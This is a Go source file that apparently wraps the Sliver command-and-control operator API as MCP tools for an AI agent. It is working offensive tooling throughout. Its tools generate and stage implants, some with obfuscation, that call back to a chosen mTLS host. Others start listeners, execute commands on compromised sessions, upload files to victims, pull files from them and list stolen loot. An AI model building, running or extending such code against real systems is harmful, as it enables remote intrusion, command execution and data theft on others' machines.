package server

// Structured Sliver C2 over its gRPC API.
//
// The tmux console tools (mcp_c2.go) drive Sliver like a human would; these
// tools speak the operator API directly, so results are typed JSON instead of
// scraped terminal text. The operator config is the JSON written by
// `new-operator` in the server console (~/.sliver-client/configs/*.cfg):
// lhost/lport plus the CA, client certificate and key (PEM).
//
// The tool set is advertised only when a config file is resolvable; the
// console tools remain as the interactive fallback.

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/Autumn-27/artex/mcpserver"
	actool "github.com/Autumn-27/norma/tool"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials"
)

// sliverConfig is the subset of the operator config this bridge needs.
type sliverConfig struct {
	Operator      string `json:"operator"`
	LHost         string `json:"lhost"`
	LPort         int    `json:"lport"`
	Token         string `json:"token"`
	CACertificate string `json:"ca_certificate"`
	Certificate   string `json:"certificate"`
	PrivateKey    string `json:"private_key"`
}

// sliverTokenAuth sends the operator token as per-RPC metadata, exactly like
// Sliver's own client transport.
type sliverTokenAuth struct{ token string }

func (a sliverTokenAuth) GetRequestMetadata(context.Context, ...string) (map[string]string, error) {
	return map[string]string{"Authorization": "Bearer " + a.token}, nil
}

func (sliverTokenAuth) RequireTransportSecurity() bool { return true }

// sliverConfigPath resolves ARTEX_SLIVER_CONFIG, else a single
// ~/.sliver-client/configs/*.cfg.
func sliverConfigPath() (string, error) {
	if p := strings.TrimSpace(os.Getenv("ARTEX_SLIVER_CONFIG")); p != "" {
		return p, nil
	}
	home, err := os.UserHomeDir()
	if err != nil {
		return "", err
	}
	matches, _ := filepath.Glob(filepath.Join(home, ".sliver-client", "configs", "*.cfg"))
	switch len(matches) {
	case 0:
		return "", errors.New("no Sliver operator config found: run `new-operator` in the Sliver server console, or set ARTEX_SLIVER_CONFIG")
	case 1:
		return matches[0], nil
	default:
		return "", fmt.Errorf("%d Sliver operator configs found: set ARTEX_SLIVER_CONFIG to pick one", len(matches))
	}
}

func loadSliverConfig() (*sliverConfig, error) {
	path, err := sliverConfigPath()
	if err != nil {
		return nil, err
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("read Sliver config %s: %w", path, err)
	}
	cfg := &sliverConfig{}
	if err := json.Unmarshal(raw, cfg); err != nil {
		return nil, fmt.Errorf("parse Sliver config %s: %w", path, err)
	}
	if cfg.LHost == "" || cfg.LPort == 0 || cfg.Certificate == "" || cfg.PrivateKey == "" || cfg.CACertificate == "" || cfg.Token == "" {
		return nil, fmt.Errorf("Sliver config %s is incomplete (lhost/lport/token/certificate/private_key/ca_certificate)", path)
	}
	return cfg, nil
}

// verifySliverCert validates the server chain against the operator CA. Sliver's
// own client verifies the root only (the server certificate is not issued for
// the dial address), so hostname verification is skipped deliberately.
func verifySliverCert(pool *x509.CertPool, rawCerts [][]byte) error {
	if len(rawCerts) == 0 {
		return errors.New("no server certificate")
	}
	cert, err := x509.ParseCertificate(rawCerts[0])
	if err != nil {
		return err
	}
	opts := x509.VerifyOptions{Roots: pool, Intermediates: x509.NewCertPool()}
	for _, raw := range rawCerts[1:] {
		if intermediate, err := x509.ParseCertificate(raw); err == nil {
			opts.Intermediates.AddCert(intermediate)
		}
	}
	_, err = cert.Verify(opts)
	return err
}

// dialSliver connects to the operator endpoint. Callers close the connection.
func dialSliver() (rpcpb.SliverRPCClient, *grpc.ClientConn, error) {
	cfg, err := loadSliverConfig()
	if err != nil {
		return nil, nil, err
	}
	cert, err := tls.X509KeyPair([]byte(cfg.Certificate), []byte(cfg.PrivateKey))
	if err != nil {
		return nil, nil, fmt.Errorf("Sliver client certificate: %w", err)
	}
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM([]byte(cfg.CACertificate)) {
		return nil, nil, errors.New("Sliver CA certificate is not valid PEM")
	}
	tlsCfg := &tls.Config{
		Certificates:       []tls.Certificate{cert},
		RootCAs:            pool,
		InsecureSkipVerify: true, // root-only verification, see verifySliverCert
		VerifyPeerCertificate: func(rawCerts [][]byte, _ [][]*x509.Certificate) error {
			return verifySliverCert(pool, rawCerts)
		},
	}
	conn, err := grpc.NewClient(fmt.Sprintf("%s:%d", cfg.LHost, cfg.LPort),
		grpc.WithTransportCredentials(credentials.NewTLS(tlsCfg)),
		grpc.WithPerRPCCredentials(sliverTokenAuth{token: cfg.Token}),
		// Implant binaries and file transfers are far larger than gRPC's 4 MB
		// default; Sliver's own client raises these limits too.
		grpc.WithDefaultCallOptions(grpc.MaxCallRecvMsgSize(512<<20), grpc.MaxCallSendMsgSize(512<<20)))
	if err != nil {
		return nil, nil, err
	}
	return rpcpb.NewSliverRPCClient(conn), conn, nil
}

// sliverTool builds one MCP tool: it checks the config, dials, runs, and always
// closes the connection.
func (s *Server) sliverTool(name, desc string, schema map[string]any, run func(ctx context.Context, rpc rpcpb.SliverRPCClient, args json.RawMessage) (any, error)) mcpserver.Tool {
	return mcpserver.Tool{
		Name: name, Description: desc, InputSchema: schema,
		Call: func(ctx context.Context, args json.RawMessage) (string, bool, error) {
			ctx, cancel := context.WithTimeout(ctx, 9*time.Minute)
			defer cancel()
			rpc, conn, err := dialSliver()
			if err != nil {
				return err.Error(), true, nil
			}
			defer conn.Close()
			out, err := run(ctx, rpc, args)
			if err != nil {
				return err.Error(), true, nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return err.Error(), true, nil
			}
			return string(b), false, nil
		},
	}
}

func (s *Server) mcpStructuredC2Tools() []mcpserver.Tool {
	if _, err := sliverConfigPath(); err != nil {
		return nil
	}
	tools := []mcpserver.Tool{
		s.sliverVersionTool(),
		s.sliverSessionsTool(),
		s.sliverBeaconsTool(),
		s.sliverJobsTool(),
		s.sliverMTLSListenerTool(),
		s.sliverExecTool(),
		s.sliverUploadTool(),
		s.sliverDownloadTool(),
		s.sliverKillTool(),
		s.sliverLootTool(),
		s.sliverGenerateTool(),
		s.sliverStageTool(),
	}
	return tools
}

func (s *Server) sliverVersionTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_version", "Sliver server version and platform.",
		map[string]any{"type": "object", "properties": map[string]any{}},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, _ json.RawMessage) (any, error) {
			v, err := rpc.GetVersion(ctx, &commonpb.Empty{})
			if err != nil {
				return nil, err
			}
			return map[string]any{"major": v.Major, "minor": v.Minor, "patch": v.Patch, "commit": v.Commit, "os": v.OS, "arch": v.Arch}, nil
		})
}

func (s *Server) sliverSessionsTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_sessions", "List active Sliver sessions (interactive implants).",
		map[string]any{"type": "object", "properties": map[string]any{}},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, _ json.RawMessage) (any, error) {
			resp, err := rpc.GetSessions(ctx, &commonpb.Empty{})
			if err != nil {
				return nil, err
			}
			out := make([]map[string]any, 0, len(resp.Sessions))
			for _, session := range resp.Sessions {
				out = append(out, map[string]any{
					"id": session.ID, "name": session.Name, "hostname": session.Hostname,
					"username": session.Username, "os": session.OS, "arch": session.Arch,
					"transport": session.Transport, "remote_address": session.RemoteAddress,
					"pid": session.PID, "last_checkin": session.LastCheckin,
				})
			}
			return map[string]any{"count": len(out), "sessions": out}, nil
		})
}

func (s *Server) sliverBeaconsTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_beacons", "List Sliver beacons (async implants).",
		map[string]any{"type": "object", "properties": map[string]any{}},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, _ json.RawMessage) (any, error) {
			resp, err := rpc.GetBeacons(ctx, &commonpb.Empty{})
			if err != nil {
				return nil, err
			}
			b, _ := json.Marshal(resp)
			var out any
			_ = json.Unmarshal(b, &out)
			return out, nil
		})
}

func (s *Server) sliverJobsTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_jobs", "List active Sliver listeners/jobs.",
		map[string]any{"type": "object", "properties": map[string]any{}},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, _ json.RawMessage) (any, error) {
			resp, err := rpc.GetJobs(ctx, &commonpb.Empty{})
			if err != nil {
				return nil, err
			}
			out := make([]map[string]any, 0, len(resp.Active))
			for _, job := range resp.Active {
				out = append(out, map[string]any{
					"job_id": job.ID, "name": job.Name, "description": job.Description,
					"protocol": job.Protocol, "port": job.Port, "domains": job.Domains,
				})
			}
			return map[string]any{"count": len(out), "jobs": out}, nil
		})
}

func (s *Server) sliverMTLSListenerTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_mtls_listener",
		"Start an mTLS Sliver listener on host:port.",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"host": map[string]any{"type": "string", "description": "Listen host (e.g. 127.0.0.1)."},
				"port": map[string]any{"type": "integer", "description": "Listen port."},
			},
			"required": []any{"host", "port"},
		},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, raw json.RawMessage) (any, error) {
			var a struct {
				Host string `json:"host"`
				Port int    `json:"port"`
			}
			if err := json.Unmarshal(raw, &a); err != nil {
				return nil, err
			}
			if a.Host == "" || a.Port <= 0 || a.Port > 65535 {
				return nil, errors.New("host and a valid port are required")
			}
			job, err := rpc.StartMTLSListener(ctx, &clientpb.MTLSListenerReq{Host: a.Host, Port: uint32(a.Port)})
			if err != nil {
				return nil, err
			}
			out := map[string]any{"job_id": job.JobID, "type": job.Type}
			if job.MTLSConf != nil {
				out["host"], out["port"] = job.MTLSConf.Host, job.MTLSConf.Port
			}
			return out, nil
		})
}

// sliverGuardedCall runs a C2 action through the task guard (when a task is
// given), using the ARTEX tool name/input the guard already understands.
func (s *Server) sliverGuardedCall(ctx context.Context, task *Task, toolName string, guardInput map[string]any, action func(ctx context.Context) (any, error)) (string, bool, error) {
	tool := s.sessionShellTool(toolName, map[string]any{"type": "object"}, func(ctx context.Context, _ json.RawMessage) (actool.Result, error) {
		out, err := action(ctx)
		if err != nil {
			return actool.Errorf(err.Error()), nil
		}
		b, err := json.Marshal(out)
		if err != nil {
			return actool.Errorf(err.Error()), nil
		}
		return actool.Text(string(b)), nil
	})
	args, _ := json.Marshal(guardInput)
	return s.mcpCall(ctx, task, tool, args)
}

func (s *Server) sliverExecTool() mcpserver.Tool {
	return mcpserver.Tool{
		Name:        "c2_sliver_exec",
		Description: "Execute a command on a Sliver session and return its output.",
		InputSchema: map[string]any{
			"type": "object",
			"properties": map[string]any{
				"session_id": map[string]any{"type": "string", "description": "Target session id."},
				"path":       map[string]any{"type": "string", "description": "Executable path."},
				"args":       map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "Arguments."},
				"timeout":    map[string]any{"type": "integer", "description": "Seconds (default 60)."},
				"task_id":    map[string]any{"type": "integer", "description": "Optional ARTEX task id for guard scoping."},
			},
			"required": []any{"session_id", "path"},
		},
		Call: func(ctx context.Context, raw json.RawMessage) (string, bool, error) {
			args, taskID, err := splitMCPTaskID(raw)
			if err != nil {
				return err.Error(), true, nil
			}
			task, err := s.mcpSessionTask(ctx, taskID)
			if err != nil {
				return err.Error(), true, nil
			}
			var a struct {
				SessionID string   `json:"session_id"`
				Path      string   `json:"path"`
				Args      []string `json:"args"`
				Timeout   int64    `json:"timeout"`
			}
			if err := json.Unmarshal(args, &a); err != nil {
				return err.Error(), true, nil
			}
			if a.SessionID == "" || a.Path == "" {
				return "session_id and path are required", true, nil
			}
			if a.Timeout <= 0 {
				a.Timeout = 60
			}
			command := strings.TrimSpace(a.Path + " " + strings.Join(a.Args, " "))
			return s.sliverGuardedCall(ctx, task, "Bash", map[string]any{"command": command}, func(ctx context.Context) (any, error) {
				rpc, conn, err := dialSliver()
				if err != nil {
					return nil, err
				}
				defer conn.Close()
				resp, err := rpc.Execute(ctx, &sliverpb.ExecuteReq{
					Path: a.Path, Args: a.Args, Output: true,
					Request: &commonpb.Request{SessionID: a.SessionID, Timeout: a.Timeout},
				})
				if err != nil {
					return nil, err
				}
				out := map[string]any{"status": resp.Status, "pid": resp.Pid,
					"stdout": string(resp.Stdout), "stderr": string(resp.Stderr)}
				if resp.Response != nil && resp.Response.Err != "" {
					out["error"] = resp.Response.Err
				}
				return out, nil
			})
		},
	}
}

func (s *Server) sliverUploadTool() mcpserver.Tool {
	return mcpserver.Tool{
		Name:        "c2_sliver_upload",
		Description: "Upload a file to a Sliver session. Give either local_path (read on the ARTEX host) or data_base64.",
		InputSchema: map[string]any{
			"type": "object",
			"properties": map[string]any{
				"session_id":  map[string]any{"type": "string", "description": "Target session id."},
				"remote_path": map[string]any{"type": "string", "description": "Destination path on the target."},
				"local_path":  map[string]any{"type": "string", "description": "Local file to read."},
				"data_base64": map[string]any{"type": "string", "description": "Raw content, base64."},
				"task_id":     map[string]any{"type": "integer", "description": "Optional ARTEX task id for guard scoping."},
			},
			"required": []any{"session_id", "remote_path"},
		},
		Call: func(ctx context.Context, raw json.RawMessage) (string, bool, error) {
			args, taskID, err := splitMCPTaskID(raw)
			if err != nil {
				return err.Error(), true, nil
			}
			task, err := s.mcpSessionTask(ctx, taskID)
			if err != nil {
				return err.Error(), true, nil
			}
			var a struct {
				SessionID  string `json:"session_id"`
				RemotePath string `json:"remote_path"`
				LocalPath  string `json:"local_path"`
				DataBase64 string `json:"data_base64"`
			}
			if err := json.Unmarshal(args, &a); err != nil {
				return err.Error(), true, nil
			}
			if a.SessionID == "" || a.RemotePath == "" {
				return "session_id and remote_path are required", true, nil
			}
			var data []byte
			if a.LocalPath != "" {
				data, err = os.ReadFile(a.LocalPath)
				if err != nil {
					return err.Error(), true, nil
				}
			} else if a.DataBase64 != "" {
				data, err = base64.StdEncoding.DecodeString(a.DataBase64)
				if err != nil {
					return "data_base64: " + err.Error(), true, nil
				}
			} else {
				return "local_path or data_base64 is required", true, nil
			}
			return s.sliverGuardedCall(ctx, task, "Bash", map[string]any{"command": "upload -> " + a.RemotePath}, func(ctx context.Context) (any, error) {
				rpc, conn, err := dialSliver()
				if err != nil {
					return nil, err
				}
				defer conn.Close()
				resp, err := rpc.Upload(ctx, &sliverpb.UploadReq{Path: a.RemotePath, Data: data, IsIOC: true, Request: &commonpb.Request{SessionID: a.SessionID}})
				if err != nil {
					return nil, err
				}
				return map[string]any{"path": resp.Path, "size": len(data)}, nil
			})
		},
	}
}

func (s *Server) sliverDownloadTool() mcpserver.Tool {
	return mcpserver.Tool{
		Name:        "c2_sliver_download",
		Description: "Download a file from a Sliver session. With local_path it is saved there; otherwise base64 data is returned (capped).",
		InputSchema: map[string]any{
			"type": "object",
			"properties": map[string]any{
				"session_id":  map[string]any{"type": "string", "description": "Target session id."},
				"remote_path": map[string]any{"type": "string", "description": "File to read on the target."},
				"local_path":  map[string]any{"type": "string", "description": "Save here instead of returning data."},
				"max_bytes":   map[string]any{"type": "integer", "description": "Cap for inline data (default 65536)."},
			},
			"required": []any{"session_id", "remote_path"},
		},
		Call: func(ctx context.Context, raw json.RawMessage) (string, bool, error) {
			var a struct {
				SessionID  string `json:"session_id"`
				RemotePath string `json:"remote_path"`
				LocalPath  string `json:"local_path"`
				MaxBytes   int    `json:"max_bytes"`
			}
			_ = json.Unmarshal(raw, &a)
			if a.SessionID == "" || a.RemotePath == "" {
				return "session_id and remote_path are required", true, nil
			}
			if a.MaxBytes <= 0 {
				a.MaxBytes = 64 << 10
			}
			rpc, conn, err := dialSliver()
			if err != nil {
				return err.Error(), true, nil
			}
			defer conn.Close()
			resp, err := rpc.Download(ctx, &sliverpb.DownloadReq{Path: a.RemotePath, Request: &commonpb.Request{SessionID: a.SessionID}})
			if err != nil {
				return err.Error(), true, nil
			}
			out := map[string]any{"path": resp.Path, "exists": resp.Exists, "size": len(resp.Data)}
			if a.LocalPath != "" {
				if err := os.WriteFile(a.LocalPath, resp.Data, 0o600); err != nil {
					return err.Error(), true, nil
				}
				out["saved_to"] = a.LocalPath
			} else {
				data := resp.Data
				if len(data) > a.MaxBytes {
					data = data[:a.MaxBytes]
					out["truncated"] = true
				}
				out["data_base64"] = base64.StdEncoding.EncodeToString(data)
			}
			b, _ := json.Marshal(out)
			return string(b), false, nil
		},
	}
}

func (s *Server) sliverKillTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_kill", "Kill a Sliver session (with force).",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"session_id": map[string]any{"type": "string", "description": "Session to kill."},
				"force":      map[string]any{"type": "boolean", "description": "Force the kill."},
			},
			"required": []any{"session_id"},
		},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, raw json.RawMessage) (any, error) {
			var a struct {
				SessionID string `json:"session_id"`
				Force     bool   `json:"force"`
			}
			_ = json.Unmarshal(raw, &a)
			if a.SessionID == "" {
				return nil, errors.New("session_id is required")
			}
			if _, err := rpc.Kill(ctx, &sliverpb.KillReq{Force: a.Force, Request: &commonpb.Request{SessionID: a.SessionID}}); err != nil {
				return nil, err
			}
			return map[string]any{"killed": a.SessionID}, nil
		})
}

// sliverGenerateTool builds an implant through the Generate RPC. The binary is
// always written to disk (a 15 MB payload must never enter the model context)
// and only its metadata is returned.
func (s *Server) sliverGenerateTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_generate",
		"Generate a Sliver implant for an mTLS listener. The binary is saved to save_path (or a temp path) and only its metadata is returned.",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"mtls_lhost": map[string]any{"type": "string", "description": "mTLS listener host the implant calls back to."},
				"mtls_lport": map[string]any{"type": "integer", "description": "mTLS listener port."},
				"os":         map[string]any{"type": "string", "description": "Target OS (default linux)."},
				"arch":       map[string]any{"type": "string", "description": "Target arch (default amd64)."},
				"name":       map[string]any{"type": "string", "description": "Implant name (optional)."},
				"beacon":     map[string]any{"type": "boolean", "description": "Build a beacon instead of a session implant."},
				"interval":   map[string]any{"type": "integer", "description": "Beacon interval seconds (default 60)."},
				"jitter":     map[string]any{"type": "integer", "description": "Beacon jitter seconds (default 30)."},
				"obfuscate":  map[string]any{"type": "boolean", "description": "Symbol obfuscation (slower build)."},
				"save_path":  map[string]any{"type": "string", "description": "Where to write the binary."},
			},
			"required": []any{"mtls_lhost", "mtls_lport"},
		},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, raw json.RawMessage) (any, error) {
			var a struct {
				MTLSHost  string `json:"mtls_lhost"`
				MTLSPort  int    `json:"mtls_lport"`
				OS        string `json:"os"`
				Arch      string `json:"arch"`
				Name      string `json:"name"`
				Beacon    bool   `json:"beacon"`
				Interval  int64  `json:"interval"`
				Jitter    int64  `json:"jitter"`
				Obfuscate bool   `json:"obfuscate"`
				SavePath  string `json:"save_path"`
			}
			if err := json.Unmarshal(raw, &a); err != nil {
				return nil, err
			}
			if a.MTLSHost == "" || a.MTLSPort <= 0 || a.MTLSPort > 65535 {
				return nil, errors.New("mtls_lhost and a valid mtls_lport are required")
			}
			if a.OS == "" {
				a.OS = "linux"
			}
			if a.Arch == "" {
				a.Arch = "amd64"
			}
			if a.Interval <= 0 {
				a.Interval = 60
			}
			if a.Jitter <= 0 {
				a.Jitter = 30
			}
			cfg := &clientpb.ImplantConfig{
				GOOS:             a.OS,
				GOARCH:           a.Arch,
				TemplateName:     "sliver",
				Format:           clientpb.OutputFormat_EXECUTABLE,
				IsBeacon:         a.Beacon,
				BeaconInterval:   a.Interval,
				BeaconJitter:     a.Jitter,
				ObfuscateSymbols: a.Obfuscate,
				C2: []*clientpb.ImplantC2{
					{URL: fmt.Sprintf("mtls://%s:%d", a.MTLSHost, a.MTLSPort)},
				},
				IncludeMTLS:      true,
				HTTPC2ConfigName: "default",
			}
			resp, err := rpc.Generate(ctx, &clientpb.GenerateReq{Name: a.Name, Config: cfg})
			if err != nil {
				return nil, err
			}
			if resp.File == nil || len(resp.File.Data) == 0 {
				return nil, errors.New("Sliver returned an empty implant")
			}
			path := strings.TrimSpace(a.SavePath)
			if path == "" {
				path = filepath.Join(os.TempDir(), "rtops-implant-"+resp.ImplantBuildID)
			}
			if err := os.WriteFile(path, resp.File.Data, 0o700); err != nil {
				return nil, err
			}
			return map[string]any{
				"implant_name": resp.ImplantName,
				"build_id":     resp.ImplantBuildID,
				"file_name":    resp.File.Name,
				"size":         len(resp.File.Data),
				"saved_to":     path,
			}, nil
		})
}

// sliverStageTool prepares a build for staging through a stager listener.
func (s *Server) sliverStageTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_stage",
		"Stage a generated implant build (for a TCP stager listener).",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"build_id": map[string]any{"type": "string", "description": "Implant build id from c2_sliver_generate."},
			},
			"required": []any{"build_id"},
		},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, raw json.RawMessage) (any, error) {
			var a struct {
				BuildID string `json:"build_id"`
			}
			_ = json.Unmarshal(raw, &a)
			if a.BuildID == "" {
				return nil, errors.New("build_id is required")
			}
			if _, err := rpc.StageImplantBuild(ctx, &clientpb.ImplantStageReq{Build: []string{a.BuildID}}); err != nil {
				return nil, err
			}
			return map[string]any{"staged": a.BuildID}, nil
		})
}

func (s *Server) sliverLootTool() mcpserver.Tool {
	return s.sliverTool("c2_sliver_loot", "List the loot Sliver stored (names and sizes, not content).",
		map[string]any{"type": "object", "properties": map[string]any{}},
		func(ctx context.Context, rpc rpcpb.SliverRPCClient, _ json.RawMessage) (any, error) {
			resp, err := rpc.LootAll(ctx, &commonpb.Empty{})
			if err != nil {
				return nil, err
			}
			out := make([]map[string]any, 0, len(resp.Loot))
			for _, loot := range resp.Loot {
				out = append(out, map[string]any{
					"id": loot.ID, "name": loot.Name, "file_type": loot.FileType.String(),
					"origin_host_uuid": loot.OriginHostUUID, "size": loot.Size,
				})
			}
			return map[string]any{"count": len(out), "loot": out}, nil
		})
}
